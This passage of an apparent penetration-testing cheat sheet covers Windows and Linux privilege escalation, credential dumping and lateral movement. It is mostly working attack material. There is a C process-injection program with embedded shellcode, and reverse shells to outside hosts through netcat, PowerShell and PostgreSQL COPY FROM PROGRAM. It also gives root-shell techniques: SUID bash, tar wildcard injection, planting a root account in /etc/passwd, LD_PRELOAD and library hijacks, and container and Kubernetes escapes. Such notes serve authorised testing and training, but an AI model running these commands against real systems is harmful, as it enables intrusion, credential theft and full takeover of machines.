3. impacket-secretsdump -sam SAM -system SYSTEM local
```
### ntds.dit
```
impacket-secretsdump -ntds /home/kali/Desktop/Active\ Directory/ntds.dit -system /home/kali/Desktop/registry/SYSTEM local
```
### Powershell to get interactive shell as another user
```
ps > $env:ComputerName
ps > $user = "CONTROL\hector"
ps > $pass = "l33th4x0rhector"
ps > $secstr = New-Object -TypeName System.Security.SecureString
ps > $pass.ToCharArray() | ForEach-Object {$secstr.AppendChar($_)}
ps > $cred = new-object -typename System.Management.Automation.PSCredential -argumentlist $user, $secstr
ps > Invoke-Command -Computer localhost -Credential $cred -ScriptBlock { whoami }
ps > Invoke-Command -ScriptBlock {\windows\temp\nc.exe -e cmd 10.10.14.13 5555 } -computer localhost
```
### Check $RECYCLE.BIN
```
cd C:\$RECYCLE.BIN
dir /AH (display hidden files)
```

### Pass the Hash
```
#If hashes are obtained through some means, then use psexec and smbexec and obtain the shell as a different user.
pth-winexe -U JEEVES/administrator%aad3b43XXXXXXXX35b51404ee:e0fb1fb857XXXXXXXX238cbe81fe00 //10.129.26.210 cmd.exe
```
### Basic Process Injection
basic.cpp
```
#include <iostream>
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <tlhelp32.h>

int main(int argc, char *argv[])
{
    unsigned char shellcode[] = "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50\x52"
        "\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52\x18\x48"
        "\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9"
        "\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41"
        "\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52\x20\x8b\x42\x3c\x48"
        "\x01\xd0\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x67\x48\x01"
        "\xd0\x50\x8b\x48\x18\x44\x8b\x40\x20\x49\x01\xd0\xe3\x56\x48"
        "\xff\xc9\x41\x8b\x34\x88\x48\x01\xd6\x4d\x31\xc9\x48\x31\xc0"
        "\xac\x41\xc1\xc9\x0d\x41\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c"
        "\x24\x08\x45\x39\xd1\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0"
        "\x66\x41\x8b\x0c\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04"
        "\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59"
        "\x41\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48"
        "\x8b\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
        "\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b\x6f"
        "\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd\x9d\xff"
        "\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb"
        "\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff\xd5\x6e\x6f\x74"
        "\x65\x70\x61\x64\x00";
  
    char* a = argv[1];
    DWORD pid = atoi(a);
    printf("this pid is: %d\n", pid);
    HANDLE hproc = OpenProcess(PROCESS_ALL_ACCESS, 0, pid);
    printf("the handle is: %x\n", hproc);
    LPVOID remoteBuffer = VirtualAllocEx(hproc, NULL, sizeof(shellcode), (MEM_RESERVE | MEM_COMMIT), PAGE_EXECUTE_READWRITE);
    printf("the remote buffer is allocated at: 0x%llx\n", remoteBuffer);
    WriteProcessMemory(hproc, remoteBuffer, shellcode, sizeof(shellcode), NULL);
    HANDLE remoteThread = CreateRemoteThread(hproc, NULL, 0, (LPTHREAD_START_ROUTINE)remoteBuffer, NULL, 0, NULL);
    CloseHandle(hproc);
}
```
Basic.exe pid of process run by root(tasklist /FO TABLE /NH)
### Advanced Process Injection
```
compile AdvancedProcessInjection.cpp
AdvancedProcessInjection.exe pid
```
### CVE-2019-1388(GUI Access Required)
* find a program that can trigger the UAC prompt screen
* select "Show more details"
* select "Show information about the publisher's certificate"
* click on the "Issued by" URL link it will prompt a browser interface.
* wait for the site to be fully loaded & select "save as" to prompt a explorer window for "save as".
* on the explorer window address path, enter the cmd.exe full path:
C:\WINDOWS\system32\cmd.exe

* now you'll have an escalated privileges command prompt.
### Listing Writable Directories
accesschk64.exe /accepteula -uwdqs "%USERNAME%" C:\
### User/Computer Description Field
Get-LocalUser  
Get-WmiObject -Class Win32_OperatingSystem | select Description
### Mount VHDX/VMDK
```
where /R C:\ *.vhd *.vhdx *.vmdk
```
###### Mount VMDK on Linux
```
guestmount -a SQL01-disk1.vmdk -i --ro /mnt/vmdk
```
###### Mount VHD/VHDX on Linux
```
guestmount --add WEBSRV10.vhdx  --ro /mnt/vhdx/ -m /dev/sda1
```
### Breakout
https://www.pentestpartners.com/security-blog/breaking-out-of-citrix-and-other-restricted-desktop-environments/  
https://node-security.com/posts/breaking-out-of-windows-environments/
### Interacting with users
###### Traffic Capture
```
sudo python net-creds.py -i eth0
python net-creds.py -p pcapfile
sudo tcpdump -i lo -A | grep "pass" #Password sniffing using tcpdump
```
###### Process Command Lines
```
while ($true)
{
    $process1 = Get-WmiObject Win32_Process | Select-Object -ExpandProperty CommandLine
    Start-Sleep 1
    $process2 = Get-WmiObject Win32_Process | Select-Object -ExpandProperty CommandLine

    Compare-Object -ReferenceObject $process1 -DifferenceObject $process2 |
        Format-List *

    Write-Host "----------------------------------------"
}
```
###### Malicious SCF and Lnk file
NTLM_theft
# Linux
>In Linux, when checking permissions, the directory's permissions take priority over the file's permissions.
### Basic Enumeration
```
-perm mode permission bits are exactly set
-perm -mode all of permission bits are set
-perm /mode any of permission bits are set

watch -n 1 "ps -aux | grep pass" #Checking processes for credentials
sudo tcpdump -i lo -A | grep "pass" #Password sniffing using tcpdump

mount  
lsblk #Listing all available drives  
cat /etc/fstab #Listing mounted drives
cat /etc/fstab | grep -v "#" | column -t  #Unmounted File Systems
df -h  #Mounted File Systems

printers
lpstat

dpkg -l #Installed applications on Debian system
apt list --installed | tr "/" " " | cut -d" " -f1,3 | sed 's/[0-9]://g' | tee -a installed_pkgs.list  #Installed Packages
```
### Test Whether your current user can mount anything without sudo
```
grep -vE '^\s*#|^\s*$' /etc/fstab
```
### Dump the command-line arguments of running processes from /proc
```
find /proc -name cmdline -exec cat {} \; 2>/dev/null | tr " " "\n"
```
### .shellrc (.bashrc or .zshrc)
>Custom initialization commands when user logs in by appending commands into .shellrc file such as .bashrc or .zshrc

<img width="1060" height="788" alt="image" src="https://github.com/user-attachments/assets/fd51216e-2b20-4c8b-9fba-5e823c98e391" />

### SSH Private Key
> Always remember to check if there is ssh private key under any user's .ssh folder

### Directory Permissions
>A directory is handled differently from a file. Read access gives the right to consult the list of its contents (files and directories). Write access allows creating or deleting files. Finally, execute access allows crossing through the directory to access its contents (using the cd command, for example).
### Sudo Permission
```
sudo -l (if anything interesting, go look for in GTFOBins)
```
```
sudo -l:
User user1 may run the following commands on xxx-host:
    (user2 : user2) NOPASSWD: /bin/bash

sudo -u user2 /bin/bash
```
### Priviledge Escalation Script
```
#!/bin/bash
chmod +s /bin/bash

/bin/bash -p
```
### AutoEnumeration
```
LinEnum.sh
linpeas.sh  
./lse.sh -l 1 -i
python3 beroot.py
python3 beroot.py --password user_pwd
python2 linuxprivchecker.py
```
### Nday exploits
```
CVE-2021-3156 sudo Baron Samedit 2 sudo 1.8.2-1.8.32,1.9.0-1.9.5 downloadlink:https://codeload.github.com/worawit/CVE-2021-3156/zip/main
CVE-2025-32463 sudo 1.9.14 up to 1.9.17 (all p‑revisions) on most Linux distributions
CVE-2019-14287 sudo < 1.8.28 (prerequisite - It had to allow a user in the /etc/sudoers file to execute a specific command or it had to allow a user to execute a specific command with sudo, exploit with sudo -u#-1 /bin/bash)
screen-4.5.0-pe_CVE-2017-5618
cve-2023-22809-Sudoedit-bypass-in-Sudo 1.8.0 - 1.9.12p1.sh
snapd-local-pe-prior_to_2.371_CVE-2019-7304.py
cve-2021-4034-polkit, requires pkexec < 121
CVE-2021-3560 polkit < 0.119 (pkcheck --version)
udisks LPE on all linux distributions and versions CVE-2025-6018 & CVE-2025-6019, requires udisksctl command
CVE-2026-109618 / CVE-2026-109619 php2shell, impacts php5.4<php8.5.12
```
### Kernel exploits
```
OS version:
cat /etc/issue  
cat /etc/os-release  
Kernel Version and Architecture: 
uname -a

./linux-exploit-suggester-2.pl -k 2.6.32

CVE-2025-21756-linuxkernel5.5-6.13.4
CVE-2018-18955_Linux_kernel_4.15.x_through_4.19.x_before_4.19.2
CVE-2022-32250-Linux-Kernel-requires4.1-5.18.2-LPE
dirtycow-linux_kernel_requires2.6.22-4.8.3_CVE-2016-5195
Dirty-Pipe-requireLinux5.8+_CVE-2022-0847.sh
CVE-2019-13272 linux3.16.52-5.1.17, requires pkexec command
CVE-2021-3493 Linux Kernel 4.14-5.8, <ubuntu 20.10
CVE-2021-22555 Linux Kernel 2.6 - 5.11
CVE-2022-25636 Linux Kernel 5.4 through 5.6.10
CVE-2022-1015 Linux Kernel <5.16.18
CVE-2023-32233 Linux Kernel up to version 6.3.1
CVE-2026-43284 Linux Kernel 4.11 <7.0.5
```
### Abusing $PATH
>Creating a script or program in a directory specified in the PATH will make it executable from any directory on the system
```
1.find a suid program that runs command without absolute path
2. check If current user can write to path under $PATH or use "export PATH=/tmp:$PATH" to add custom path to $PATH
```
### Abusing NFS
```
1. Find no_root_sqush in /etc/exports
2. Check if there is writable share in /etc/exports
3. check mountable share with "showmount -e ip"
4. kali: mkdir /tmp/nfs
5. kali: mount -o rw ip:/tmp /tmp/nfs
6. compile nfs.c with "gcc -static nfs.c -o nfs"
nfs.c:
#include <unistd.h>
#include <stdlib.h>
int main() {
    setgid(0);
    setuid(0);
    system("/bin/bash");
    return 0;
}
7. put nfs in kali's /tmp/nfs
8. sudo chown root:root /tmp/nfs/nfs
9. kali: chmod +sx nfs
10. execute nfs in target machine
```
### GTFOBins
```
GTFOBins is a curated list of Unix binaries that can be used to bypass local security restrictions in misconfigured systems.
```
### Pspy - Unprivileged Linux Process Snooping
Pspy is a command line tool designed to snoop on processes without need for root permissions. It allows you to see commands run by other users, cron jobs, etc. as they execute. Great for enumeration of Linux systems in CTFs. Also great to demonstrate your colleagues why passing secrets as arguments on the command line is a bad idea.

### Enumerating Device Drivers and Kernel Modules
1. lsmod  
2. /sbin/modinfo libata  
![image](https://github.com/KiritoLoveAsuna/Penetration-Testing/assets/38044499/20c73182-d439-43a4-a3b5-f1fee987821c)

### SUID permissions (anything interesting, to look for in GTFOBins)
>SUID and SGID allow the current user to execute the file with the rights of the owner (setuid) or the owner's group (setgid)  

-rwsr-xr-x 1 root(owner) root(owner of group) 320160 Feb 17  2020 /usr/bin/find  
  
SUID files
```
find / -perm -4000 -type f 2>/dev/null
```
SGID files
>If u have egid set, means having permissions of the root group (for example, being able to access certain files owned by the root group)
```
find / -type f -perm -g+s -exec ls -al {} \; 2>/dev/null
```
```
cp with suid perm:

cd /tmp
wget //192.168.1.108/passwd(get new /etc/passwd under /tmp)
cp passwd /etc/passwd

msfvenom -p cmd/unix/reverse_netcat lhost=192.168.1.108 lport=1234 R
cp raj.sh /etc/cron.hourly/
ls -al /etc/cron.hourly/
```

```
vim.basic with suid:

vim.basic /etc/passwd
```

```
screen-4.5.0 with suid:
https://github.com/X0RW3LL/XenSpawn/blob/main/spawn.sh

sudo ./spawn.sh Xenial
sudo systemd-nspawn -M Xenial
#Spawning container MACHINE_NAME on /var/lib/machines/Xenial 
#Press ^] three times within 1s to kill container.

root@Xenial:gcc -fPIC -shared -ldl -o /tmp/libhax.so /tmp/libhax.c
root@Xenial:~# gcc -o rootshell -L libhax.so rootshell.c

#transfer libhax.so and rootshell to target machine's /tmp/
cd /etc
umask 000 # because
screen(with suid) -D -m -L ld.so.preload echo -ne  "\x0a/tmp/libhax.so" # newline needed
screen(with suid) -ls # screen itself is setuid, so...
/tmp/rootshell

#To completely remove the container from your system, you can use machinectl as follows
kali@kali:sudo machinectl remove MACHINE_NAME
```
### Priviledged Groups
https://www.drakeaxelrod.com/notes/linux/privileged-groups
###### Abusing lxd | lxc group
First we need to have container images
```
lxc image import ubuntu-template.tar.xz --alias ubuntutemp
lxc image list
lxc init ubuntutemp privesc -c security.privileged=true
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
lxc start privesc
lxc exec privesc /bin/bash | lxc exec privesc /bin/sh
```
###### Abusing docker group
```
if no docker in linux: wget https://master.dockerproject.com/linux/x86_64/docker -O docker
```
```
/tmp/docker -H unix:///app/docker.sock(docker.sock file path) ps
/tmp/docker -H unix:///app/docker.sock(docker.sock file path) run --rm -d --privileged -v /:/hostsystem main_app(image name)
/tmp/docker -H unix:///app/docker.sock(docker.sock file path) ps
/tmp/docker -H unix:///app/docker.sock(docker.sock file path) exec -it 7ae3bcc818af(new container id) /bin/bash
```
Abusing writable docker.sock file when current user not in root or docker group but still have write permission over docker.sock
```
docker image ls
REPOSITORY                           TAG                 IMAGE ID       CREATED         SIZE
ubuntu                               20.04               20fffa419e3a   2 days ago    72.8MB

docker -H unix:///var/run/docker.sock(docker.sock file path) run -v /:/mnt --rm -it ubuntu(REPOSITORY name) chroot /mnt bash
```
### Abusing Capability  
| Capability | Description |
|---|---|
| `cap_setuid` | Allows a process to set its effective user ID, which can be used to gain the privileges of another user, including the root user. |
| `cap_setgid` | Allows a process to set its effective group ID, which can be used to gain the privileges of another group, including the root group. |
| `cap_sys_admin` | Provides a broad range of administrative privileges, including the ability to perform many actions reserved for the root user, such as modifying system settings and mounting and unmounting file systems. |
| `cap_dac_override` | Allows bypassing of file read, write, and execute permission checks. |
```
/usr/sbin/getcap -r / 2>/dev/null
```
###### Exploiting CAP_SETUID
![image](https://github.com/KiritoLoveAsuna/Penetration-Testing/assets/38044499/d14b5115-a1a3-45fd-a23a-c4823198184f)
![image](https://github.com/KiritoLoveAsuna/Penetration-Testing/assets/38044499/e7e8b730-4760-4848-849e-394aaca5c74e)
###### Exploiting cap_dac_override on vim.basic
```
echo -e ':%s/^root:[^:]*:/root::/\nwq!' | /usr/bin/vim.basic -es /etc/passwd
$ cat /etc/passwd | head -n1 (Now we can use the command su to log in as root without being asked for the password)
```
### Cronjob to elevate privilege
> Tip : Always remember to check if the file has executable perm when cron job runs it, otherwise even root runs it, doesn't execute the file

> Tip : If the full path of the script is not defined, cron will refer to the paths listed under the PATH variable in the /etc/crontab file
```
crontab -l
ls -al /etc/cron*
```
1. use 'find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null' to check world writable file, then use pspy to check for cronjobs
###### Writable Directories
```
find / -path /proc -prune -o -type d -perm -o+w 2>/dev/null
```
###### Writable Files
```
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null
```
###### Cron using a script with a wildcard (Wildcard Injection)
```
[root@RedHat_test ~]# man tar
 -c新建打包文件，同 -v一起使用 查看过程中打包文件名
 -v压缩或解压过程中，显示过程
 -f要操作的文件名
 -r表示增加文件，把要增加的文件追加在压缩文件的末尾
 -t表示查看文件，查看文件中的文件内容
 -x解压文件
 -z通过gzip方式压缩或解压，最后以.tar.gz 为后缀
 -j通过bzip2方式压缩或解压，最后以.tar.br2 为后缀。压缩后大小小于.tar.gz
 -u更新压缩文件中的内容
 -p保留绝对路径，即允许备份数据中含有根目录
 -P保留数据原来权限及属性
```
```
CronJob:
*/2 * * * * root cd /opt/admin && tar -zxf /tmp/backup.tar.gz *

Solution:
cd /opt/admin
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > \
/opt/admin/pwn.sh

touch /opt/admin/--checkpoint=1
touch /opt/admin/--checkpoint-action=exec=sh\ pwn.sh
touch /tmp/backup.tar.gz

The Actual Bash Interpretation:
/opt/admin: tar -zxf /tmp/backup.tar.gz --checkpoint-action=exec=sh pwn.sh  --checkpoint=1  pwn.sh
```
To Exploit:
```
/tmp/bash -p
```
### Insecure file permission /etc/passwd
 ```
 1. check if users have write permission
 2. openssl passwd evil:
 $1$eWmYOQrX$UHeqHr4pKVFfx1rrFK05B1
openssl passwd -1 -salt hack password123
 3. echo "root2:$1$eWmYOQrX$UHeqHr4pKVFfx1rrFK05B1:0:0:root:/root:/bin/bash" >> /etc/passwd
 4. su root2, enter passwd as evil
 ```
### Writable /etc/sudoers
```
$username ALL=(ALL) NOPASSWD: ALL
$username ALL=(ALL:ALL) ALL
```
Allow members of group sudo to execute any command
```
%sudo	ALL=(ALL:ALL) ALL
```
Allow members of group admin to execute any command
```
%admin 	ALL=(ALL:ALL) ALL
```
### Abusing LD_PRELOAD

```
If LD_PRELOAD is explicitly defined in the sudoers file or sudo -l

env_keep += LD_PRELOAD
```
```
Compile the following shared object using the C code below with gcc -fPIC -shared -o shell.so shell.c -nostartfiles

#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/sh");
}

We can now use this shared object file when launching any program our user can run with sudo:
sudo LD_PRELOAD=/tmp/shell.so find
```
### Shared Object Hijacking
>Potential Target: SUID Binary payroll  or user can run binary with sudo

Displays the location of the object and the hexadecimal address where it is loaded into memory for each of a program's dependencies.
```
ldd binary
```
Libraries in RUNPATH are given preference over other folders
```
htb-student@NIX02:~$ readelf -d payroll  | grep PATH

0x000000000000001d (RUNPATH)            Library runpath: [/development]
```
Before compiling a library, we need to find the function name called by the binary.
```
htb-student@NIX02:~$ ldd payroll

linux-vdso.so.1 (0x00007ffd22bbc000)
libshared.so => /development/libshared.so (0x00007f0c13112000)
/lib64/ld-linux-x86-64.so.2 (0x00007f0c1330a000)

htb-student@NIX02:~$ cp /lib/x86_64-linux-gnu/libc.so.6 /development/libshared.so
htb-student@NIX02:~$ ./payroll 

./payroll: symbol lookup error: ./payroll: undefined symbol: dbquery
```
Compile a shared object which includes dbquery function
```
#include<stdio.h>
#include<stdlib.h>
#include<unistd.h>

void dbquery() {
    printf("Malicious library loaded\n");
    setuid(0);
    system("/bin/sh -p");
}

gcc src.c -fPIC -shared -o /development/libshared.so
./payroll
```
### Python Library Hijacking | Python Module Hijacking | Python Path Hijacking
Prerequisites:
1. A privileged process imports a module by name — apache_restart.py runs as root and does import call and import urllib.
2. Python's import resolution prioritizes the current working directory (or script directory) — In Python 3, sys.path[0] is the directory of the script being executed. So when root runs python3 /home/frank/apache_restart.py, Python first looks in /home/frank/ for call.py and urllib.py.
3. An unprivileged user controls a directory on that search path — /home/frank/ is owned and writable by the frank user.
4. The attacker plants a malicious module with a trusted name — Writing urllib.py into /home/frank/ causes root's Python process to import the attacker's code instead of the legitimate urllib module.  

Library Path(We must have write permissions to one of the paths having a higher priority on the list)
>In Python, each version has a specified order in which libraries (modules) are searched and imported from. The order in which Python imports modules from are based on a priority system, meaning that paths higher on the list take priority over ones lower on the list.
```
Python Library Path in Order by Priority = python3 -c 'import sys; print(sys.path)'
code executed result = ['', '/usr/lib/python38.zip', '/usr/lib/python3.8', '/usr/lib/python3.8/lib-dynload', '/usr/local/lib/python3.8/dist-packages', '/usr/lib/python3/dist-packages']

tip: if pythonpath is set, syspath[1] = pythonpath
```
Abuse writable pythonpath variable
```
htb-student@lpenix:~$ sudo -l 

Matching Defaults entries for htb-student on ACADEMY-LPENIX:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User htb-student may run the following commands on ACADEMY-LPENIX:
    (ALL : ALL) SETENV: NOPASSWD: /usr/bin/python3
```
```
sudo PYTHONPATH=/tmp/ /usr/bin/python3 ./privileged_python_script
```
### Postgresql to RCE
```
To run system commands on Linux or Windows, we need to use the PROGRAM parameter. We start with creating a table; we can name — shell.

pg_read_server_files — allow reading files
pg_write_server_files — allow writing to files
pg_execute_server_program — allow executing commands directly into the operating system.

GRANT pg_execute_server_program TO username;
GRANT pg_read_server_files TO username;
GRANT pg_write_server_files TO username;


command execution:
CREATE TABLE shell(output text);
COPY shell FROM PROGRAM 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.45.226 1234 >/tmp/f';
```
### Check Sensitive files
```
check zip,gz,7z,stix,rar,conf,config,sh, .config under each user
```
### Escaping Restricted Shells
https://vk9-sec.com/linux-restricted-shell-bypass/  
##### Export Enabled
```
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```
##### Man Enabled
```
MAN_DISABLE_SECCOMP=1 man -P '/bin/sh -c "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; export PATH; exec /bin/sh -i </dev/tty >/dev/tty 2>&1"' man
```
##### vim Enabled
```
vim
:set shell=/bin/sh|:shell
:set shell=/bin/bash|:shell
:!/bin/bash
```
### Abusing Services
###### Kubernetes
```
kubeletctl -i --server target_ip pods | curl https://10.129.10.11:10250/pods -k | jq .
kubeletctl -i --server 10.129.10.11 scan rce
┌─────────────────────────────────────────────────────────────────────────────────────────────────────┐
│                                   Node with pods vulnerable to RCE                                  │
├───┬──────────────┬────────────────────────────────────┬─────────────┬─────────────────────────┬─────┤
│   │ NODE IP      │ PODS                               │ NAMESPACE   │ CONTAINERS              │ RCE │
├───┼──────────────┼────────────────────────────────────┼─────────────┼─────────────────────────┼─────┤
│   │              │                                    │             │                         │ RUN │
├───┼──────────────┼────────────────────────────────────┼─────────────┼─────────────────────────┼─────┤
│ 1 │ 10.129.10.11 │ nginx                              │ default     │ nginx                   │ +   │
├───┼──────────────┼────────────────────────────────────┼─────────────┼─────────────────────────┼─────┤
│ 2 │              │ etcd-steamcloud                    │ kube-system │ etcd                    │ -   │
├───┼──────────────┼────────────────────────────────────┼─────────────┼─────────────────────────┼─────┤

kubeletctl -i --server 10.129.10.11 exec "id" -p nginx -c nginx
kubeletctl -i --server 10.129.10.11 exec "cat /var/run/secrets/kubernetes.io/serviceaccount/token" -p nginx -c nginx | tee -a k8.token
kubeletctl --server 10.129.10.11 exec "cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt" -p nginx -c nginx | tee -a ca.crt
export token=`cat k8.token`
kubectl --token=$token --certificate-authority=ca.crt --server=https://10.129.10.11:6443 auth can-i --list
Resources										Non-Resource URLs	Resource Names	Verbs 
selfsubjectaccessreviews.authorization.k8s.io		[]					[]				[create]
selfsubjectrulesreviews.authorization.k8s.io		[]					[]				[create]
pods											[]					[]				[get create list]
...SNIP...

kubectl --token=$token --certificate-authority=ca.crt --server=https://10.129.96.98:6443 apply -f privesc.yaml
kubectl --token=$token --certificate-authority=ca.crt --server=https://10.129.96.98:6443 get pods
NAME	READY	STATUS	RESTARTS	AGE
nginx	1/1		Running	0			23m
privesc	1/1		Running	0			12s

kubeletctl --server 10.129.10.11 exec "cat /root/root/.ssh/id_rsa" -p privesc -c privesc
```
privesc.yaml
```
apiVersion: v1
kind: Pod
metadata:
  name: privesc
  namespace: default
spec:
  containers:
  - name: privesc
    image: nginx:1.14.2
    volumeMounts:
    - mountPath: /root
      name: mount-root-into-mnt
  volumes:
  - name: mount-root-into-mnt
    hostPath:
       path: /
  automountServiceAccountToken: true
  hostNetwork: true
```
###### Logrotate
Prerequisites
```
vulnerable versions:
3.8.6
3.11.0
3.15.0
3.18.0
Logrotate running as root (default on most Linux distributions)
User has write access to log files or parent directories

# Look for writable log files
find / -name "*.log" -writable 2>/dev/null
```
exploit
```
git clone https://github.com/whotwagner/logrotten.git
gcc logrotten.c -o logrotten
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > payload
echo "trigger rotation" >> path_of_writable_log_file
./logrotten -p payloadfile /home/htb-student/backups/access.log
```
###### Hijacking Tmux Session
Prerequisites
```
1. There is already a tmux process running by root like below
ps aux | grep tmux

root      4806  0.0  0.1  29416  3204 ?        Ss   06:27   0:00 tmux -S /shareds new -s debugsess

2. Current User or user's group has write permission over tmux session: /shareds
htb@NIX02:~$ ls -la /shareds 
srw-rw---- 1 root devs 0 Sep  1 06:27 /shareds

htb@NIX02:~$ id
uid=1000(htb) gid=1000(htb) groups=1000(htb),1011(devs)
```
Exploit
```
tmux -S /shareds
```
